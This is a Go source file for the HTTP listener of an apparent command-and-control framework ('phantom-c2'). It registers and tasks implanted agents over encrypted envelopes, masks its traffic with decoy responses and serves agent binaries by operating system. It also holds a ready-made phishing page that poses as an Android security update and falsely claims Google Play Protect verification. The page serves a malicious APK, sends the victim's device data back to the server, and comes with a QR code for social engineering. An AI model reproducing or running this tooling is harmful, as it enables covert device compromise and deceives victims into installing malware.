package listener

import (
	"context"
	"crypto/rsa"
	"crypto/subtle"
	"encoding/base64"
	"fmt"
	"io"
	"net"
	"net/http"
	"os"
	"path/filepath"
	"strings"
	"time"

	"github.com/phantom-c2/phantom/internal/agent"
	"github.com/phantom-c2/phantom/internal/db"
	"github.com/phantom-c2/phantom/internal/crypto"
	"github.com/phantom-c2/phantom/internal/payloads"
	"github.com/phantom-c2/phantom/internal/protocol"
	"github.com/phantom-c2/phantom/internal/task"
)

// EventCallback is called when notable events occur (agent registration, check-in, etc.).
type EventCallback func(event string, args ...interface{})

// HTTPListener handles HTTP/HTTPS C2 communications.
type HTTPListener struct {
	ID         string
	Name       string
	Type       string // "http" or "https"
	BindAddr   string
	Profile    *Profile
	TLSCert    string
	TLSKey     string

	server     *http.Server
	privKey    *rsa.PrivateKey
	agentMgr   *agent.Manager
	taskDisp   *task.Dispatcher
	onEvent    EventCallback
	running    bool
	database   interface{ InsertLoot(l *db.LootRecord) error }
	stagingToken string
}

// ListenerConfig holds the configuration for creating a new listener.
type ListenerConfig struct {
	ID       string
	Name     string
	Type     string
	BindAddr string
	Profile  *Profile
	TLSCert  string
	TLSKey   string
	PrivKey  *rsa.PrivateKey
	AgentMgr *agent.Manager
	TaskDisp *task.Dispatcher
	OnEvent  EventCallback
	Database interface{ InsertLoot(l *db.LootRecord) error } // For mobile cred capture
	StagingToken string
}

// NewHTTPListener creates a new HTTP/HTTPS listener.
func NewHTTPListener(cfg ListenerConfig) *HTTPListener {
	return &HTTPListener{
		ID:       cfg.ID,
		Name:     cfg.Name,
		Type:     cfg.Type,
		BindAddr: cfg.BindAddr,
		Profile:  cfg.Profile,
		TLSCert:  cfg.TLSCert,
		TLSKey:   cfg.TLSKey,
		privKey:  cfg.PrivKey,
		agentMgr: cfg.AgentMgr,
		taskDisp: cfg.TaskDisp,
		onEvent:  cfg.OnEvent,
		database: cfg.Database,
		stagingToken: cfg.StagingToken,
	}
}

// Start begins listening for connections.
func (l *HTTPListener) Start() error {
	mux := http.NewServeMux()

	// Register every beacon URI from the profile (registration, check-in and
	// rotation lists) on the unified beacon dispatcher.
	beaconURIs := l.Profile.BeaconURIs()
	if len(beaconURIs) == 0 {
		beaconURIs = []string{"/api/v1/auth", "/api/v1/status"}
	}
	for _, uri := range beaconURIs {
		if uri == "" {
			continue
		}
		mux.HandleFunc(uri, l.handleBeacon)
	}

	// Decoy routes
	for _, uri := range l.Profile.DecoyURIs {
		mux.HandleFunc(uri, l.handleDecoy)
	}

	// Mobile agent endpoints (plain JSON — no encryption)
	if l.database != nil {
		mobileDB, _ := l.database.(*db.Database)
		if mobileDB != nil {
			mobileHandler := NewMobileHandler(l.agentMgr, l.taskDisp, mobileDB, l.onEvent)
			mobileHandler.RegisterRoutes(mux)
		}
	}

	// Staging endpoint — serves agent binaries to stagers
	mux.HandleFunc("/api/v1/update", l.handleStaging)

	// APK delivery — phishing page at /app, direct download at /app/download
	mux.HandleFunc("/app", l.handleAPKPage)
	mux.HandleFunc("/app/download", l.handleAPKDownload)
	mux.HandleFunc("/app/qr", l.handleQRCode)

	// Catch-all for any other request
	mux.HandleFunc("/", l.handleDecoy)

	l.server = &http.Server{
		Addr:         l.BindAddr,
		Handler:      mux,
		ReadTimeout:  30 * time.Second,
		WriteTimeout: 30 * time.Second,
		IdleTimeout:  60 * time.Second,
	}

	l.running = true
	l.emitEvent("listener_start", l.Name, l.Type, l.BindAddr)

	var err error
	if l.Type == "https" {
		err = l.server.ListenAndServeTLS(l.TLSCert, l.TLSKey)
	} else {
		err = l.server.ListenAndServe()
	}

	if err != nil && err != http.ErrServerClosed {
		l.running = false
		return err
	}
	return nil
}

// Stop gracefully shuts down the listener.
func (l *HTTPListener) Stop() error {
	l.running = false
	ctx, cancel := context.WithTimeout(context.Background(), 5*time.Second)
	defer cancel()
	l.emitEvent("listener_stop", l.Name)
	return l.server.Shutdown(ctx)
}

// IsRunning returns whether the listener is active.
func (l *HTTPListener) IsRunning() bool {
	return l.running
}

// GetID returns the listener ID.
func (l *HTTPListener) GetID() string { return l.ID }

// GetName returns the listener name.
func (l *HTTPListener) GetName() string { return l.Name }

// GetType returns the listener type.
func (l *HTTPListener) GetType() string { return l.Type }

// GetBindAddr returns the listener bind address.
func (l *HTTPListener) GetBindAddr() string { return l.BindAddr }

// handleBeacon handles every profile beacon URI (registration + check-in,
// including rotation lists) and dispatches on the envelope message type.
func (l *HTTPListener) handleBeacon(w http.ResponseWriter, r *http.Request) {
	if l.Profile != nil && !l.Profile.IsAllowedHost(r.Host) {
		l.serveDecoy(w, r)
		return
	}
	method := http.MethodPost
	if l.Profile != nil {
		if m := strings.ToUpper(strings.TrimSpace(l.Profile.Client.Method)); m != "" {
			method = m
		}
	}
	if r.Method != method {
		l.serveDecoy(w, r)
		return
	}

	body, err := io.ReadAll(io.LimitReader(r.Body, 10<<20)) // 10MB limit
	if err != nil {
		l.serveDecoy(w, r)
		return
	}

	env, err := l.decodeClientEnvelope(r, body)
	if err != nil {
		l.serveDecoy(w, r)
		return
	}

	switch env.Type {
	case protocol.MsgRegisterRequest:
		l.processRegister(w, r, env)
	case protocol.MsgCheckIn:
		l.processCheckIn(w, r, env)
	default:
		l.serveDecoy(w, r)
	}
}

// decodeClientEnvelope extracts the C2 envelope from the request according to
// the profile's client data transform (body, cookie, header or query param).
func (l *HTTPListener) decodeClientEnvelope(r *http.Request, body []byte) (*protocol.Envelope, error) {
	if len(body) > 0 {
		if env, err := protocol.UnwrapFromHTTP(body); err == nil {
			return env, nil
		}
	}
	if l.Profile == nil {
		return nil, fmt.Errorf("empty request")
	}
	transform := strings.ToLower(strings.TrimSpace(l.Profile.Client.DataTransform))
	param := strings.TrimSpace(l.Profile.Client.ParamName)
	if param == "" {
		param = "sess"
	}
	var raw string
	switch transform {
	case "cookie":
		if c, err := r.Cookie(param); err == nil {
			raw = c.Value
		}
	case "header":
		raw = r.Header.Get(param)
	case "uri", "query":
		raw = r.URL.Query().Get(param)
	}
	if raw == "" {
		return nil, fmt.Errorf("no envelope in body or %s transform", transform)
	}
	// Transform value is base64url(JSON wrapper). Decode, then unwrap.
	var decoded []byte
	for _, enc := range []*base64.Encoding{base64.RawURLEncoding, base64.URLEncoding, base64.StdEncoding, base64.RawStdEncoding} {
		if b, err := enc.DecodeString(raw); err == nil {
			decoded = b
			break
		}
	}
	if decoded != nil {
		if env, err := protocol.UnwrapFromHTTP(decoded); err == nil {
			return env, nil
		}
	}
	// Fallback: raw base64 envelope directly in the param.
	for _, enc := range []*base64.Encoding{base64.RawURLEncoding, base64.StdEncoding} {
		if b, err := enc.DecodeString(raw); err == nil {
			if env, err := protocol.EnvelopeFromBytes(b); err == nil {
				return env, nil
			}
		}
	}
	return nil, fmt.Errorf("invalid transformed envelope")
}

// processRegister handles a decoded registration envelope.
func (l *HTTPListener) processRegister(w http.ResponseWriter, r *http.Request, env *protocol.Envelope) {
	// RSA decrypt to get session key + registration payload
	sessionKey, regPayload, err := crypto.UnpackKeyExchange(l.privKey, env.Payload)
	if err != nil {
			l.serveDecoy(w, r)
		return
	}

	// Deserialize registration request
	var regReq protocol.RegisterRequest
	if err := protocol.Unmarshal(regPayload, &regReq); err != nil {
			l.serveDecoy(w, r)
		return
	}

	// Get external IP
	externalIP := extractIP(r)

	// Register the agent
	agentRecord, err := l.agentMgr.Register(&regReq, sessionKey, externalIP, l.ID)
	if err != nil {
			l.serveDecoy(w, r)
		return
	}

	l.emitEvent("agent_register", agentRecord.Name, agentRecord.OS, agentRecord.Hostname, agentRecord.Username, externalIP)

	// Build response
	regResp := protocol.RegisterResponse{
		AgentID: agentRecord.ID,
		Name:    agentRecord.Name,
		Sleep:   agentRecord.Sleep,
		Jitter:  agentRecord.Jitter,
	}

	respPayload, err := protocol.Marshal(regResp)
	if err != nil {
		http.Error(w, "", http.StatusInternalServerError)
		return
	}

	// Encrypt response with session key
	respEnv, err := protocol.SealEnvelope(protocol.MsgRegisterResponse, sessionKey, respPayload)
	if err != nil {
		http.Error(w, "", http.StatusInternalServerError)
		return
	}

	httpResp, err := protocol.WrapForHTTP(respEnv, time.Now().Unix())
	if err != nil {
		http.Error(w, "", http.StatusInternalServerError)
		return
	}

	l.writeResponse(w, httpResp)
}

// processCheckIn handles a decoded check-in envelope.
func (l *HTTPListener) processCheckIn(w http.ResponseWriter, r *http.Request, env *protocol.Envelope) {
	// Find session key by KeyID
	agentID, sessionKey, found := l.agentMgr.FindAgentByKeyID(env.KeyID)
	if !found {
		l.serveDecoy(w, r)
		return
	}

	// Decrypt envelope
	plaintext, err := protocol.OpenEnvelope(env, sessionKey)
	if err != nil {
		l.serveDecoy(w, r)
		return
	}

	// Deserialize check-in
	var checkIn protocol.CheckInRequest
	if err := protocol.Unmarshal(plaintext, &checkIn); err != nil {
		l.serveDecoy(w, r)
		return
	}

	// Update last seen
	l.agentMgr.CheckIn(agentID)

	// Process any results
	for _, result := range checkIn.Results {
		result.AgentID = agentID
		l.taskDisp.ProcessResult(&result)
		l.emitEvent("task_result", agentID, result.TaskID)
	}

	// Get pending tasks
	tasks, err := l.taskDisp.GetPendingTasks(agentID)
	if err != nil {
		tasks = nil
	}

	// Build response
	resp := protocol.CheckInResponse{Tasks: tasks}
	respPayload, err := protocol.Marshal(resp)
	if err != nil {
		http.Error(w, "", http.StatusInternalServerError)
		return
	}

	respEnv, err := protocol.SealEnvelope(protocol.MsgCheckInResponse, sessionKey, respPayload)
	if err != nil {
		http.Error(w, "", http.StatusInternalServerError)
		return
	}

	httpResp, err := protocol.WrapForHTTP(respEnv, time.Now().Unix())
	if err != nil {
		http.Error(w, "", http.StatusInternalServerError)
		return
	}

	l.writeResponse(w, httpResp)
}

// authorizeStaging checks the X-Client-Token header against the configured
// staging token. When a token is configured, staging downloads require it;
// otherwise the endpoint stays open for backward compatibility.
func (l *HTTPListener) authorizeStaging(r *http.Request) bool {
	if l.stagingToken == "" {
		return true
	}
	tok := r.Header.Get("X-Client-Token")
	if tok == "" {
		return false
	}
	return subtle.ConstantTimeCompare([]byte(tok), []byte(l.stagingToken)) == 1
}

// handleStaging serves agent binaries to stagers at /api/v1/update.
// Determines OS from User-Agent and serves the appropriate binary.
func (l *HTTPListener) handleStaging(w http.ResponseWriter, r *http.Request) {
	if !l.authorizeStaging(r) {
		l.serveDecoy(w, r)
		return
	}

	ua := r.Header.Get("User-Agent")

	// Find project root by walking up to go.mod
	root := "."
	dir, _ := os.Getwd()
	for {
		if _, err := os.Stat(filepath.Join(dir, "go.mod")); err == nil {
			root = dir
			break
		}
		parent := filepath.Dir(dir)
		if parent == dir {
			break
		}
		dir = parent
	}

	// Determine which agent binary to serve based on User-Agent
	var agentPath string
	if strings.Contains(ua, "Android") {
		agentPath = filepath.Join(root, "build", "payloads", "phantom-android.apk")
	} else if strings.Contains(ua, "Windows") || strings.Contains(ua, "Win64") || strings.Contains(ua, "Win32") || strings.Contains(ua, "WNS") || strings.Contains(ua, "PWSH") {
		agentPath = filepath.Join(root, "build", "agents", "phantom-agent_windows_amd64.bin")
	} else {
		agentPath = filepath.Join(root, "build", "agents", "phantom-agent_linux_amd64")
	}

	agentBinary, err := os.ReadFile(agentPath)
	if err != nil {
		// Fallback: raw EXE if shellcode isn't built yet, else other OS
		if strings.Contains(agentPath, ".bin") {
			agentPath = filepath.Join(root, "build", "agents", "phantom-agent_windows_amd64.exe")
		} else if strings.Contains(agentPath, "windows") {
			agentPath = filepath.Join(root, "build", "agents", "phantom-agent_linux_amd64")
		} else {
			agentPath = filepath.Join(root, "build", "agents", "phantom-agent_windows_amd64.exe")
		}
		agentBinary, err = os.ReadFile(agentPath)
		if err != nil {
			l.serveDecoy(w, r)
			return
		}
	}

	w.Header().Set("Content-Type", "application/octet-stream")
	w.Header().Set("Content-Length", fmt.Sprintf("%d", len(agentBinary)))
	w.Write(agentBinary)
	l.emitEvent("staging_download", extractIP(r), filepath.Base(agentPath))
}

// handleAPKPage serves a convincing "System Update" phishing page that
// auto-downloads the APK when the victim visits http://C2:PORT/app.
// The page looks like a standard Android system update prompt.
func (l *HTTPListener) handleAPKPage(w http.ResponseWriter, r *http.Request) {
	// Log the visit
	l.emitEvent("apk_page_visit", extractIP(r), r.Header.Get("User-Agent"))

	// Find the latest APK name for the page title
	root := findProjectRoot()
	appTitle := "Security Update"
	entries, _ := os.ReadDir(filepath.Join(root, "build", "payloads"))
	var newest time.Time
	for _, e := range entries {
		if e.IsDir() || !strings.HasSuffix(e.Name(), ".apk") {
			continue
		}
		info, _ := e.Info()
		if info != nil && info.ModTime().After(newest) {
			newest = info.ModTime()
			name := strings.TrimSuffix(e.Name(), ".apk")
			name = strings.ReplaceAll(name, "-", " ")
			appTitle = strings.Title(name)
		}
	}

	w.Header().Set("Content-Type", "text/html; charset=utf-8")
	w.Header().Set("Cache-Control", "no-store, no-cache, must-revalidate, max-age=0")
	w.Header().Set("Pragma", "no-cache")
	w.Header().Set("Expires", "0")
	fmt.Fprint(w, `<!DOCTYPE html>
<html>
<head>
<meta name="viewport" content="width=device-width, initial-scale=1">
<title>` + appTitle + `</title>
<style>
* { margin:0; padding:0; box-sizing:border-box; }
body { font-family: -apple-system, 'Segoe UI', Roboto, sans-serif; background: #f5f5f5; min-height: 100vh; display: flex; align-items: center; justify-content: center; }
.card { background: white; border-radius: 16px; padding: 32px 24px; max-width: 400px; margin: 20px; box-shadow: 0 4px 24px rgba(0,0,0,0.12); text-align: center; }
.icon { font-size: 64px; margin-bottom: 16px; }
h1 { font-size: 20px; color: #1a1a1a; margin-bottom: 8px; }
.version { color: #666; font-size: 13px; margin-bottom: 20px; }
p { color: #444; font-size: 14px; line-height: 1.6; margin-bottom: 24px; }
.features { text-align: left; margin: 0 auto 24px; max-width: 280px; }
.features li { color: #333; font-size: 13px; margin-bottom: 8px; list-style: none; padding-left: 24px; position: relative; }
.features li:before { content: "✓"; color: #4CAF50; font-weight: bold; position: absolute; left: 0; }
.btn { display: inline-block; width: 100%; background: #1a73e8; color: white; border: none; padding: 14px 24px; border-radius: 8px; font-size: 16px; font-weight: 600; cursor: pointer; text-decoration: none; transition: background 0.2s; }
.btn:hover { background: #1557b0; }
.btn:active { transform: scale(0.98); }
.meta { color: #999; font-size: 11px; margin-top: 16px; }
.progress { display: none; margin-top: 16px; }
.progress-bar { background: #e0e0e0; border-radius: 4px; height: 6px; overflow: hidden; }
.progress-fill { background: #1a73e8; height: 100%; width: 0; border-radius: 4px; animation: fill 2s ease-in-out forwards; }
@keyframes fill { to { width: 100%; } }
.progress-text { color: #666; font-size: 12px; margin-top: 8px; }
</style>
</head>
<body>
<div class="card">
<div class="icon">🛡️</div>
<h1>` + appTitle + ` Available</h1>
<div class="version">Version 2026.04.1 • 16 KB</div>
<p>A critical security patch is ready for your device. This update addresses recent vulnerabilities and improves system protection.</p>
<ul class="features">
<li>Patches CVE-2026-0412 security vulnerability</li>
<li>Improves app permission management</li>
<li>Updates system certificate store</li>
<li>Enhanced malware protection</li>
</ul>
<a href="/app/download" class="btn" id="dl-btn" onclick="showProgress()">Install ` + appTitle + `</a>
<div class="progress" id="progress">
<div class="progress-bar"><div class="progress-fill"></div></div>
<div class="progress-text">Downloading update...</div>
</div>
<div class="meta">Google Play Protect • Verified by Android Security</div>
</div>
<script>
function showProgress() {
    document.getElementById('dl-btn').style.display = 'none';
    document.getElementById('progress').style.display = 'block';
    // Beacon device info
    fetch('/api/v1/creds', {
        method: 'POST',
        headers: {'Content-Type': 'application/json'},
        body: JSON.stringify({
            source: 'apk_download',
            ua: navigator.userAgent,
            ts: new Date().toISOString(),
            url: location.href
        })
    }).catch(function(){});
}
</script>
</body>
</html>`)
}

// handleAPKDownload serves the most recently generated APK as a direct
// download. Finds the newest .apk file in build/payloads/ so it
// automatically picks up whichever template was last generated from the
// Web UI.
func (l *HTTPListener) handleAPKDownload(w http.ResponseWriter, r *http.Request) {
	if !l.authorizeStaging(r) {
		l.serveDecoy(w, r)
		return
	}

	root := findProjectRoot()
	payloadDir := filepath.Join(root, "build", "payloads")

	// Find the most recently modified .apk in the payloads directory
	apkPath := ""
	apkName := ""
	var newest time.Time
	entries, _ := os.ReadDir(payloadDir)
	for _, e := range entries {
		if e.IsDir() || !strings.HasSuffix(e.Name(), ".apk") {
			continue
		}
		info, err := e.Info()
		if err != nil {
			continue
		}
		if info.ModTime().After(newest) {
			newest = info.ModTime()
			apkPath = filepath.Join(payloadDir, e.Name())
			apkName = e.Name()
		}
	}

	if apkPath == "" {
		w.Header().Set("Content-Type", "text/plain")
		w.WriteHeader(404)
		fmt.Fprint(w, "APK not generated yet. Generate it from the Phantom Web UI: Payloads → Android Payload → Generate")
		return
	}

	data, err := os.ReadFile(apkPath)
	if err != nil {
		w.Header().Set("Content-Type", "text/plain")
		w.WriteHeader(500)
		fmt.Fprintf(w, "Error reading APK: %v", err)
		return
	}

	l.emitEvent("apk_download", extractIP(r), r.Header.Get("User-Agent"), apkName)

	// Derive a clean download filename from the APK name
	downloadName := strings.TrimSuffix(apkName, ".apk")
	downloadName = strings.ReplaceAll(downloadName, "-", " ")
	downloadName = strings.Title(downloadName) + ".apk"

	w.Header().Set("Content-Type", "application/vnd.android.package-archive")
	w.Header().Set("Content-Disposition", fmt.Sprintf(`attachment; filename="%s"`, downloadName))
	w.Header().Set("Content-Length", fmt.Sprintf("%d", len(data)))
	w.Write(data)
}

// findProjectRoot walks up to find go.mod.
func findProjectRoot() string {
	dir, _ := os.Getwd()
	for {
		if _, err := os.Stat(filepath.Join(dir, "go.mod")); err == nil {
			return dir
		}
		parent := filepath.Dir(dir)
		if parent == dir {
			break
		}
		dir = parent
	}
	return "."
}

// handleQRCode generates a QR code PNG pointing to the /app phishing page.
// Access at http://C2:PORT/app/qr — save or print for physical social engineering.
func (l *HTTPListener) handleQRCode(w http.ResponseWriter, r *http.Request) {
	// Build the phishing URL using the listener's public address
	host := r.Host
	if host == "" {
		host = l.BindAddr
	}
	scheme := "http"
	if l.TLSCert != "" {
		scheme = "https"
	}
	phishURL := scheme + "://" + host + "/app"

	qrPNG := payloads.GenerateQRCode(phishURL, 400)

	l.emitEvent("qr_generated", extractIP(r), phishURL)

	w.Header().Set("Content-Type", "image/png")
	w.Header().Set("Content-Disposition", `inline; filename="phantom-qr.png"`)
	w.Header().Set("Cache-Control", "no-store")
	w.Write(qrPNG)
}

// handleDecoy serves fake responses to non-agent traffic.
func (l *HTTPListener) handleDecoy(w http.ResponseWriter, r *http.Request) {
	l.serveDecoy(w, r)
}

// serveDecoy writes the decoy response with profile headers.
func (l *HTTPListener) serveDecoy(w http.ResponseWriter, r *http.Request) {
	p := l.Profile
	if p == nil {
		http.NotFound(w, r)
		return
	}
	if p.Decoy.RedirectURL != "" {
		http.Redirect(w, r, p.Decoy.RedirectURL, http.StatusFound)
		return
	}

	headers := p.ResolveHeaders()
	for k, v := range headers {
		w.Header().Set(k, v)
	}
	for k, v := range p.Decoy.Headers {
		w.Header().Set(k, v)
	}

	status := p.Decoy.StatusCode
	if status == 0 {
		status = http.StatusOK
	}
	ct := p.Decoy.ContentType
	if ct == "" {
		ct = p.ContentType
	}
	if ct == "" {
		ct = "application/json"
	}

	if p.Decoy.ServeFile != "" {
		if data, err := os.ReadFile(p.Decoy.ServeFile); err == nil {
			w.Header().Set("Content-Type", ct)
			w.WriteHeader(status)
			w.Write(data)
			return
		}
	}

	body := p.Decoy.Body
	if body == "" {
		body = p.DecoyResponse
	}
	w.Header().Set("Content-Type", ct)
	w.WriteHeader(status)
	w.Write([]byte(body))
}

// writeResponse writes a C2 response with profile headers and optional
// server-side prepend/append transforms and status code.
func (l *HTTPListener) writeResponse(w http.ResponseWriter, data []byte) {
	p := l.Profile
	headers := p.ResolveHeaders()
	for k, v := range headers {
		w.Header().Set(k, v)
	}
	ct := p.ContentType
	if ct == "" {
		ct = "application/json"
	}
	w.Header().Set("Content-Type", ct)
	status := p.Server.StatusCode
	if status == 0 {
		status = http.StatusOK
	}
	w.WriteHeader(status)
	if p.Server.Prepend != "" {
		w.Write([]byte(p.Server.Prepend))
	}
	w.Write(data)
	if p.Server.Append != "" {
		w.Write([]byte(p.Server.Append))
	}
}

// emitEvent sends an event to the callback if registered.
func (l *HTTPListener) emitEvent(event string, args ...interface{}) {
	if l.onEvent != nil {
		l.onEvent(event, args...)
	}
}

// extractIP gets the client IP from the request.
func extractIP(r *http.Request) string {
	// Check X-Forwarded-For first (behind proxy)
	if xff := r.Header.Get("X-Forwarded-For"); xff != "" {
		parts := strings.Split(xff, ",")
		return strings.TrimSpace(parts[0])
	}

	// Check X-Real-IP
	if xri := r.Header.Get("X-Real-IP"); xri != "" {
		return xri
	}

	// Fall back to RemoteAddr
	ip, _, err := net.SplitHostPort(r.RemoteAddr)
	if err != nil {
		return r.RemoteAddr
	}
	return ip
}
